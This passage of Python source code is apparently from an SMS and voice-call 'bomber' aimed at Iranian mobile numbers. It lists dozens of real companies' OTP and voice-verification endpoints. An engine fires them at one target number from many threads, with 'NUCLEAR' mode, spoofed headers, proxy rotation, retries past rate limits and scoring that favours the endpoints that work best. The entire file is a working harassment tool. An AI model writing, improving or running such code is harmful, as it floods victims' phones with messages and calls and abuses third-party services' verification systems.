("Paymishe(Call)","https://api.paymishe.com/api/v1/otp/voice-register","POST","json",{"mobile":"{phone_zero}"}),
("Podro(Call)","https://api.pod.ir/api/v1/otp/voice-register","POST","json",{"mobile":"{phone_zero}"}),
("Rayshomar(Call)","https://api.rayshomar.ir/api/Register/RegistrMobileVoice","POST","form_str","MobileNumber={phone_zero}"),
("Offch(Call)","https://api.offch.com/auth/voice-otp","POST","json",{"username":"{phone_zero}"}),
("iGame(Call)","https://igame.ir/api/play/voice-otp/send","POST","json",{"phone":"{phone_zero}"}),
("KavirMotor(Call)","https://kavirmotor.com/voice/send","POST","json",{"phoneNumber":"{phone_zero}"}),
("Badparak(Call)","https://badparak.com/register/request_voice_verification","POST","json",{"mobile":"{phone_zero}"}),
("Ubike(Call)","https://ubike.ir/index.php","POST","form",{"route":"extension/module/websky_otp/send_voice","telephone":"{phone_zero}"}),
("Bartarinha(Call)","https://bartarinha.com/Advertisement/Users/RequestVoiceLogin","POST","form",{"mobileNo":"{phone_zero}"}),
("Hiss(Call)","https://hiss.ir/wp-admin/admin-ajax.php","POST","form",{"phone_email":"{phone_zero}","action":"bakala_send_voice_code"}),
("Paaakar(Call)","https://api.paaakar.com/v1/customer/voice-register","POST","json",{"mobile":"{phone_zero}"}),
("AtrinElec(Call)","https://www.atrinelec.com/ajax/SendVoiceVerfiyCode","POST","form",{"mobile":"{phone_zero}"}),
("Dastaneman(Call)","https://dastaneman.com/User/SendVoiceCode","POST","form",{"mobile":"0098{phone}"}),
("HovalVakil(Call)","https://api.hovalvakil.com/api/User/SendVoiceConfirmCode","GET","params",{"userName":"{phone}"}),
("DigiGhate(Call)","https://api.digighate.com/v2/public/voice-code","GET","params",{"phone":"{phone}"}),
("Ketab.ir(Call)","https://sso-service.ketab.ir/api/v2/signup/voice-otp","GET","params",{"Mobile":"{phone_zero}","OtpSmsType":2}),
("SnappShop(Call)","https://apix.snappshop.co/auth/v1/pre-login/voice","POST","json",{"mobile":"{phone_zero}"}),
("PashikShoes(Call)","https://api.pashikshoes.com/v1/customer/voice-register","POST","json",{"mobile":"{phone_zero}"}),
("Fafait(Call)","https://api2.fafait.net/oauth/voice-check","POST","json",{"id":"{phone_zero}"}),
("Telewebion(Call)","https://gateway.telewebion.com/shenaseh/api/v2/auth/voice-step","POST","json",{"code":"98","phone":"{phone}","callStatus":"default"}),
("Caropex(Call)","https://caropex.com/api/v1/user/voice-login","POST","json",{"mobile":"{phone_zero}"}),
("Dalfak(Call)","https://www.dalfak.com/api/auth/sendVoiceVerification","POST","json",{"type":1,"value":"{phone_zero}"}),
("ParkBag(Call)","https://parkbag.com/fa/Account/RegisterOrLoginByVoice","POST","form",{"MobaileNumber":"{phone}"}),
("TelKetab(Call)","https://telketab.com/opt_field/check_voice_secret","POST","form",{"identity":"{phone_zero}"}),
("Mahouney(Call)","https://mahouney.com/fa/Account/VoiceRegister","POST","form",{"MobaileNumber":"{phone_zero}"}),
("Meidane(Call)","https://meidane.com/accounts/voice-login","POST","form",{"mobile":"{phone}"}),
("TechSiro(Call)","https://techsiro.com/send-voice-otp","POST","json",{"mobile":"{phone_zero}"}),
("NovinParse(Call)","https://novinparse.com/Page/PageAction.aspx","POST","form",{"Action":"SendVoiceVerifyCode","mobile":"{phone_zero}"}),
("TitoMarket(Call)","https://titomarket.com/index.php","POST","form",{"route":"account/login_verify/voice_verify","telephone":"{phone_zero}"}),
("NikanBike(Call)","https://nikanbike.com/","POST","form",{"controller":"authentication","fc":"module","module":"iverify","phone_mobile":"{phone_zero}","voice_call":"1"}),
("Eaccount(Call)","https://eaccount.ir/api/v1/sessions/voice_login","POST","json",{"mobile_phone":"{phone_zero}"}),
("MyDigiPay(Call)","https://app.mydigipay.com/digipay/api/users/send-voice","POST","json",{"cellNumber":"{phone_zero}"}),
("FoodCenter(Call)","https://www.foodcenter.ir/account/voice-sabt","POST","form_str","mobile={phone_zero}"),
("MoboGift(Call)","https://mobogift.com/voice-signin","POST","json",{"username":"{phone_zero}"}),
("IranTic(Call)","https://www.irantic.com/api/login/voice-request","POST","json",{"mobile":"{phone_zero}"}),
("Dadhesab(Call)","https://api.dadhesab.ir/user/voice-entry","POST","json",{"username":"{phone_zero}"}),
("RefahTea(Call)","https://refahtea.ir/wp-admin/admin-ajax.php","POST","form",{"mobile":"{phone_zero}","action":"send_voice_otp"}),
("MamiFood(Call)","https://mamifood.org/Registration.aspx/SendVoiceValidation","POST","json",{"Phone":"{phone}"}),
("WatchOnline(Call)","https://api.watchonline.shop/api/v1/voice-otp/request","POST","json",{"mobile":"{phone_zero}"}),
("Digify(Call)","https://apollo.digify.shop/graphql","POST","json",{"operationName":"Mutation","variables":{"content":{"phone_number":"{phone_zero}","type":"voice"}},"query":"mutation { merchantRegister { voiceOtpSend(content: $content) } }"}),
("PodroV(Call)","https://api.pod.ir/api/v1/otp/voice-register","POST","json",{"mobile":"{phone_zero}"}),
("AcharehV(Call)","https://api.achareh.co/v2/accounts/login/voice","POST","json",{"phone":"98{phone}"}),
("MootanrooV(Call)","https://api.mootanroo.com/api/v3/auth/send-voice-otp","POST","json",{"PhoneNumber":"{phone_zero}"}),
]

_VAR_HOSTS = ("api.", "ws.", "core.", "app.", "gw.")


def _build():
    pool, seen, calls = [], set(), []
    for n, u, m, k, b, c in RAW:
        a = _mk(n, u, m, k, b, c)
        if a["key"] in seen:
            continue
        seen.add(a["key"])
        pool.append(a)
    for n, u, m, k, b in CALL_RAW:
        a = _mk(n, u, m, k, b, True)
        if a["key"] in seen:
            continue
        seen.add(a["key"])
        calls.append(a)
    if API_VARIANTS > 1:
        for a in list(pool):
            host = urlsplit(a["url"]).hostname or ""
            if not host.startswith(_VAR_HOSTS):
                continue
            for _ in range(API_VARIANTS - 1):
                c = dict(a)
                c["url"] = a["url"].replace(host, f"api.{host}", 1)
                c["key"] = f"{c['method']}:{zlib.crc32(c['url'].encode()):08x}"
                if c["key"] in seen:
                    continue
                seen.add(c["key"])
                pool.append(c)
    pool.extend(calls)
    random.shuffle(pool)
    return pool


ALL_APIS = _build()
SMS_APIS = [a for a in ALL_APIS if not a["call"]]
CALL_APIS = [a for a in ALL_APIS if a["call"]]
log.info("pool: %s (%s sms / %s call)", len(ALL_APIS), len(SMS_APIS), len(CALL_APIS))


class Scheduler:
    REBUILD = 2.5
    EPS = 0.12

    def __init__(self, apis):
        h = store.scores()
        self._s = {a["key"]: h.get(a["key"], (0, 0.0))[0] for a in apis}
        self._e = {a["key"]: h.get(a["key"], (0, 0.0))[1] for a in apis}
        self._l = threading.Lock()
        self._o = list(apis)
        self._i = 0
        self._t = 0.0
        self._dead = set()

    def next(self):
        with self._l:
            now = time.monotonic()
            if now - self._t >= self.REBUILD:
                self._t = now
                live = [a for a in self._o if a["key"] not in self._dead]
                if len(live) >= 3:
                    self._o = live
                if random.random() < self.EPS:
                    random.shuffle(self._o)
                else:
                    self._o.sort(key=lambda a: -(self._s[a["key"]] * 0.35 + self._e[a["key"]] * 120))
                self._i = 0
            if not self._o:
                return None
            a = self._o[self._i % len(self._o)]
            self._i += 1
            return a

    def hit(self, api, res):
        with self._l:
            k = api["key"]
            cur = self._s[k]
            if res == OK:
                self._s[k] = min(60, cur + 3)
                self._e[k] = self._e[k] * 0.85 + 0.15
            elif res == FAILED:
                self._s[k] = max(-50, cur - 2)
                self._e[k] = self._e[k] * 0.85
                if self._s[k] <= -12:
                    self._dead.add(k)
            else:
                self._e[k] = self._e[k] * 0.9

    def snap(self):
        with self._l:
            return dict(self._s)

    def ema(self):
        with self._l:
            return dict(self._e)


class Bucket:
    def __init__(self, rate):
        self.rate = rate
        self.cap = max(rate, 1.0)
        self._t = self.cap
        self._ts = time.monotonic()
        self._l = threading.Lock()

    def take(self):
        with self._l:
            now = time.monotonic()
            self._t = min(self.cap, self._t + (now - self._ts) * self.rate)
            self._ts = now
            if self._t >= 1.0:
                self._t -= 1.0
                return
            d = (1.0 - self._t) / self.rate
        time.sleep(min(d, 0.2))


class Engine:
    def __init__(self, target, mode="SMS", level="weak", uid=0, method="i", value=None):
        self.target = normalize_phone(target)
        self.p = self.target[1:] if self.target.startswith("0") else self.target
        self.pz = self.target
        self.full = "+98" + self.p
        self.mode = mode.upper() if mode in MODES else "SMS"
        self.level = level if level in LEVELS else "weak"
        self.method = method if method in METHODS else "i"
        self.uid = uid
        self.value = value
        self.duration = value if self.method == "t" else None
        self.amount = value if self.method == "c" else None
        self.rounds = value if self.method == "r" else None
        cfg = LEVELS[self.level]
        self.threads = max(1, min(cfg["threads"], cfg["cap"], MAX_THREADS))
        self.bucket = Bucket(cfg["rate"]) if cfg["rate"] else None
        self._stop = threading.Event()
        self.finished = threading.Event()
        self._l = threading.Lock()
        self.sent = self.failed = self.limited = self.calls = self.total = 0
        self.round_now = 0
        self._ok_ts = time.monotonic()
        self.abort_reason = ""
        self.phase = "idle"
        self.last_names = deque(maxlen=30)
        self.codes = Counter()
        self.excs = Counter()

    @property
    def stopped(self):
        return self._stop.is_set()

    def stop(self, reason=""):
        if reason:
            self.abort_reason = reason
        self._stop.set()

    def _pool(self):
        if self.mode == "CALL":
            return CALL_APIS
        if self.mode == "NUCLEAR":
            return ALL_APIS
        return SMS_APIS

    def _r(self, v):
        if isinstance(v, dict):
            return {k: self._r(x) for k, x in v.items()}
        if isinstance(v, list):
            return [self._r(x) for x in v]
        if isinstance(v, str):
            return (v.replace("{phone_number_zero}", self.pz).replace("{phone_zero}", self.pz)
                    .replace("{phone_number_full}", self.full).replace("{phone_full}", self.full)
                    .replace("{phone_number}", self.p).replace("{phone}", self.p)
                    .replace("{t}", self.pz).replace("{intl}", self.full))
        return v

    def _send(self, api, url, kw, session):
        if api["method"] == "GET":
            return session.get(url, **kw)
        if api["kind"] == "json":
            return session.post(url, json=self._r(api["body"]), **kw)
        if api["kind"] in ("form", "form_str"):
            return session.post(url, data=self._r(api["body"]), **kw)
        return session.post(url, **kw)

    def _fire(self, api, session, retry=True):
        url = self._r(api["url"])
        kw = {"headers": spoof_headers(), "timeout": (REQUEST_TIMEOUT, REQUEST_TIMEOUT),
              "verify": VERIFY_TLS}
        if api["params"]:
            kw["params"] = self._r(api["params"])
        px = PROXIES.get()
        if px:
            kw["proxies"] = {"http": px, "https": px}
        self.last_names.append(api["name"])
        try:
            try:
                resp = self._send(api, url, kw, session)
            except requests.RequestException:
                if not px:
                    raise
                PROXIES.hit(px, False)
                kw.pop("proxies")
                resp = self._send(api, url, kw, session)
            if px:
                PROXIES.hit(px, True)
            self.codes[resp.status_code] += 1
            if resp.status_code == 429 and retry:
                try:
                    wait_s = float(resp.headers.get("Retry-After", 1) or 1)
                except ValueError:
                    wait_s = 1.0
                time.sleep(min(wait_s, 1.5))
                return self._fire(api, session, retry=False)
            try:
                body = resp.content[:8192].lower()
            except Exception:
                body = b""
            res = classify(resp.status_code, body)
            if LOG_REQUESTS:
                log.debug("%s %s │ %s │ %s", api["method"], url, resp.status_code, res)
            return res
        except requests.RequestException as e:
            self.excs[type(e).__name__] += 1
            if LOG_REQUESTS:
                log.debug("%s %s │ exc │ %s", api["method"], url, e)
            return FAILED

    def _bump(self, res, is_call):
        with self._l:
            self.total += 1
            if res == OK:
                self.sent += 1
                if is_call:
                    self.calls += 1
            elif res == LIMITED:
                self.limited += 1
            else:
                self.failed += 1

    def _one(self, sched, session, api):
        if self.bucket:
            self.bucket.take()
        try:
            res = self._fire(api, session)
        except Exception:
            log.exception("fire")
            self.excs["Other"] += 1
            res = FAILED
        sched.hit(api, res)
        self._bump(res, api["call"])
        if res == OK:
            self._ok_ts = time.monotonic()
        return res

    def _worker(self, sched, session):
        while not self._stop.is_set():
            if self.amount and self.sent >= self.amount:
                self._stop.set()
                break
            api = sched.next()
            if api is None:
                break
            self._one(sched, session, api)

    def pre_probe(self, limit=None):
        apis = self._pool()
        if not apis:
            return set()
        limit = limit or HEALTH_PROBE
        sample = random.sample(apis, min(limit, len(apis)))
        live, scores = set(), []
        lock = threading.Lock()

        def probe(a, s):
            r = self._fire(a, s, retry=False)
            with lock:
                if r == OK:
                    live.add(a["key"])
                    scores.append((a["key"], 50))
                elif r == LIMITED:
                    live.add(a["key"])
                    scores.append((a["key"], 20))
                else:
                    scores.append((a["key"], -40))

        s = _session(24)
        try:
            with ThreadPoolExecutor(max_workers=20) as p:
                list(p.map(lambda a: probe(a, s), sample))
        except Exception:
            log.exception("probe")
        finally:
            s.close()
        try:
            store.set_scores_bulk(scores)
        except sqlite3.Error:
            pass
        return live

    def snap(self, el):
        with self._l:
            s, f, lim, c, t = self.sent, self.failed, self.limited, self.calls, self.total
        cl = s + f
        return {"sent": s, "failed": f, "limited": lim, "calls": c, "attempts": t,
                "accuracy": (s / cl * 100) if cl else 0.0, "elapsed": el,
                "rps": s / max(el, 1.0), "threads": self.threads, "mode": self.mode,
                "level": self.level, "method": self.method, "target": self.target,
                "duration": self.duration, "amount": self.amount, "rounds": self.rounds,
                "round_now": self.round_now}

    def diag(self):
        return {"codes": dict(self.codes.most_common(8)), "excs": dict(self.excs.most_common(5)),
                "rss": rss_mb(), "proxies": PROXIES.alive()}

    def _base(self):
        return {"sent": 0, "failed": 0, "limited": 0, "calls": 0, "attempts": 0, "accuracy": 0.0,
                "elapsed": 0, "rps": 0, "threads": self.threads, "mode": self.mode,
                "level": self.level, "method": self.method, "target": self.target,
                "duration": self.duration, "amount": self.amount, "rounds": self.rounds,
                "round_now": 0}

    def _run_stream(self, sched, session, workers, deadline, on_progress, start):
        last_log = time.monotonic()
        with ThreadPoolExecutor(max_workers=workers) as pool:
            futs = [pool.submit(self._worker, sched, session) for _ in range(workers)]
            while not self._stop.is_set():
                time.sleep(0.5)
                if deadline and time.monotonic() >= deadline:
                    self._stop.set()
                    break
                if self.total > 60 and time.monotonic() - self._ok_ts > STALL_LIMIT:
                    self.stop("سرویس‌ها پاسخ نمی‌دهند")
                    break
                if time.monotonic() - last_log >= 20:
                    last_log = time.monotonic()
                    log.info("live %s sent=%s fail=%s rss=%sMB codes=%s exc=%s",
                             self.target, self.sent, self.failed, rss_mb(),
                             dict(self.codes.most_common(4)), dict(self.excs.most_common(2)))
                if on_progress:
                    try:
                        on_progress(self.snap(time.monotonic() - start))
                    except Exception:
                        log.exception("progress")
            self._stop.set()
            wait(futs, timeout=REQUEST_TIMEOUT + 5)

    def _run_rounds(self, apis, sched, session, workers, on_progress, start):
        total = self.rounds or 1
        for r in range(1, total + 1):
            if self._stop.is_set():
                break
            self.round_now = r
            batch = list(apis)
            random.shuffle(batch)
            with ThreadPoolExecutor(max_workers=min(workers, max(2, len(batch)))) as pool:
                futs = [pool.submit(self._one, sched, session, a) for a in batch]
                while not self._stop.is_set() and not all(f.done() for f in futs):
                    time.sleep(0.4)
                    if on_progress:
                        try:
                            on_progress(self.snap(time.monotonic() - start))
                        except Exception:
                            log.exception("progress")
                wait(futs, timeout=REQUEST_TIMEOUT + 5)
            log.info("round %s/%s %s ok=%s fail=%s", r, total, self.target, self.sent, self.failed)

    def run(self, on_progress=None, pre_sort=False):
        base = self._base()
        if self.mode != "CALL" and store.blocked(self.target):
            self.finished.set()
            return {**base, "blocked": True}
        apis = self._pool()
        if not apis:
            self.finished.set()
            return base

        if pre_sort:
            self.phase = "probe"
            try:
                live = self.pre_probe()
            except Exception:
                log.exception("pre_probe")
                live = set()
            if live:
                apis.sort(key=lambda a: 0 if a["key"] in live else 1)
        self.phase = "run"

        self._stop.clear()
        self._ok_ts = time.monotonic()
        self.codes.clear()
        self.excs.clear()
        sched = Scheduler(apis)
        start = time.monotonic()
        deadline = start + self.duration if self.duration else None
        workers = min(self.threads, max(2, len(apis)), 400)
        log.info("start %s %s %s %s workers=%s pool=%s rss=%sMB",
                 self.target, self.mode, self.level, self.method, workers, len(apis), rss_mb())

        session = _session(workers + 32)
        threading.Thread(target=self._flush, args=(sched,), daemon=True).start()

        try:
            if self.method == "r":
                self._run_rounds(apis, sched, session, workers, on_progress, start)
            else:
                self._run_stream(sched, session, workers, deadline, on_progress, start)
        except Exception:
            log.exception("run")
        finally:
            self._stop.set()
            try:
                store.save_scores(sched.snap())
                store.save_ema(sched.ema())
            except Exception:
                pass
            try:
                session.close()
            except Exception:
                pass
            self.phase = "done"
            self.finished.set()
        r = self.snap(time.monotonic() - start)
        log.info("done %s %s %s %s ok=%s lim=%s fail=%s rss=%sMB codes=%s exc=%s",
                 self.target, self.mode, self.level, self.method, r["sent"], r["limited"],
                 r["failed"], rss_mb(), dict(self.codes.most_common(6)),
                 dict(self.excs.most_common(4)))
        return r

    def _flush(self, sched):
        while not self._stop.wait(15.0):
            try:
                store.save_scores(sched.snap())
                store.save_ema(sched.ema())
            except sqlite3.Error:
                pass


def probe_sample(n=12):
    e = Engine("09123456789", "NUCLEAR", "special")
    apis = random.sample(ALL_APIS, min(n, len(ALL_APIS)))
    out = []
    s = _session(16)
    lock = threading.Lock()

    def one(a):
        try:
            url = e._r(a["url"])
            kw = {"headers": spoof_headers(), "timeout": (REQUEST_TIMEOUT, REQUEST_TIMEOUT),
                  "verify": VERIFY_TLS, "allow_redirects": True}
            if a["params"]:
                kw["params"] = e._r(a["params"])
            resp = e._send(a, url, kw, s)
            with lock:
                out.append((a["name"], resp.status_code,
                            classify(resp.status_code, resp.content[:2048].lower())))
        except Exception as exc:
            with lock:
                out.append((a["name"], 0, type(exc).__name__))

    try:
        with ThreadPoolExecutor(max_workers=12) as p:
            list(p.map(one, apis))
    finally:
        s.close()
    return out


class Health:
    def __init__(self, number):
        self.target = normalize_phone(number)
        self.engine = Engine(self.target, "NUCLEAR", "special")
        self._stop = threading.Event()
        self.lock = threading.Lock()
        self.ok = self.limited = self.dead = self.done = 0
        self.total = len(ALL_APIS)
        self.rows = []
        self._scores = []

    def stop(self):
        self._stop.set()

    def _probe(self, api, session):
        if self._stop.is_set():
            return
        res = self.engine._fire(api, session, retry=False)
        with self.lock:
            self.done += 1
            if res == OK:
                self.ok += 1
                self._scores.append((api["key"], 50))
            elif res == LIMITED:
                self.limited += 1
                self._scores.append((api["key"], 20))
            else:
                self.dead += 1
                self._scores.append((api["key"], -40))
            self.rows.append((api["name"], res))

    def run(self, on_tick=None):
        session = _session(32)
        try:
            with ThreadPoolExecutor(max_workers=24) as pool:
                futs = [pool.submit(self._probe, a, session) for a in ALL_APIS]
                while True:
                    _, pending = wait(futs, timeout=1.5)
                    if on_tick:
                        try:
                            on_tick(self)
                        except Exception:
                            log.exception("health tick")
                    if not pending or self._stop.is_set():
                        break
        finally:
            try:
                session.close()
            except Exception:
                pass
            try:
                store.set_scores_bulk(self._scores)
                store.set_set("health_ts", int(time.time()))
            except sqlite3.Error:
                pass
        return self


def start_job_loop(handler):
    def loop():
        while True:
            try:
                for job in store.due_jobs():
                    store.job_status(job["id"], "running")
                    try:
                        handler(job)
                    except Exception:
                        log.exception("job %s", job["id"])
                        store.job_status(job["id"], "failed")
            except Exception:
                log.exception("job loop")
            time.sleep(15)

    threading.Thread(target=loop, daemon=True).start()
